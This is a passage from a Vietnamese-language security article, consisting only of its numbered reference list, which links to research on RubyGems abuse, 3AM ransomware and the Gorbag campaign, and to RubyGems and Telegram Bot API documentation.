- [12] [RubyHack – Điều tra RubyGems và RubyDoc](https://www.rubyhack.ai/)
- [13] [Nghiên cứu bảo mật JFrog – Phân tích GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API RubyGems.org – các phương thức gem và webhook](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM tấn công các trường học châu Âu](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: Orcs ở biên giới (sách trắng)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [Nghiên cứu ESET - Gorbag: Orcs ở biên giới thu thập tin tình báo từ Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API Bot Telegram - sendDocument](https://core.telegram.org/bots/api#senddocument)
